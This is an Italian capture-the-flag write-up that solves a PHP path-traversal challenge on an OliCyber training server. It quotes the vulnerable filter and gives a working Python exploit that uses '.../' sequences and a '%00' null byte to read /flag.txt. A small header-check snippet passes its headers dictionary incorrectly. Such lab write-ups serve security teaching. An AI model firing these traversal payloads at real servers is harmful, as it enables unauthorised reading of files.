# Light or Dark

Prendere la flag, contenuta in ```/flag.txt``` da http://lightdark.challs.olicyber.it/. 

Utilizzando il sito normalmente si nota che il tema CSS viene preso da un file, passato come parametro URL: ```?tema=...```. Per cui si potrebbe includere il file della flag in questo parametro, ed in seguito visualizzarla ispezionando la pagina risultante, sotto il tag HTML ```<style>```. 

Il server utilizza PHP 4.4.0 e Apache 2.2.22, controllando gli headers con:
```py
headers = {'Accept-Encoding': 'identity'}
r = requests.get(URL, headers)
print(r.headers)
```
Si può avviare in locale allo stesso modo di [*PHPIsLove*](../phpislove/README.md) con un container docker, tuttavia non esiste un'immagine di docker per PHP 4.4.0, per cui il comportamento del server in locale non è esattamente quello riportato. 

Inoltre, è fornito il codice sorgente da https://training.olicyber.it/challenges#challenge-49. Per cui si può eseguire localmente come per PHPIsLove su un container docker. 
Analizzando la porzione relativa a [PHP](./index.php), si nota come sanifichi in modo grezzo possibili path traversal, e si filtra sull'estensione del file:
```php
if (preg_match("/..\//", $path)) {  // Non è bene andare in giro per il file system..
        $path = str_replace('../', './' , $path);
        
        // Facciamo un filtro sull'estensione del tema richiesto, giusto per sicurezza c:
        $error = false;
        $arr = explode(".", $path);
        $estensione = $arr[count($arr)-1];

        if($estensione != "css"){
            $error = true;
            $path = substr($path, 0, -3) . "css";
        }
    }
```
Si può aggirare la prima parte utilizzando ```.../```, venendo convertito in ```../```. Questo percorso viene salvato in una variabile ```$css = "static/css/" . $path```. 
Per caricare il file nel tag ```<style>``` si usa ```get_file_contents()```:
```php
<style>
        <?php echo file_get_contents($css); ?>
</style>
```

Per aggirare la necessità di usare l'estensione ```.css```, si può inserire un null byte, ```%00```, tra le due estensioni per impedire al filesystem di leggere la seconda estensione: ```.txt%00.css```, poiché termina la lettura della stringa a ```.txt```. 

Si verifica itera quindi con vari ```.../```, fino a trovare la soluzione:
```py
import requests

URL ="http://lightdark.challs.olicyber.it/index.php?tema="

payload = ".../.../.../.../.../flag.txt%00.css"

r = requests.get(URL+payload)
print(r.text)
```
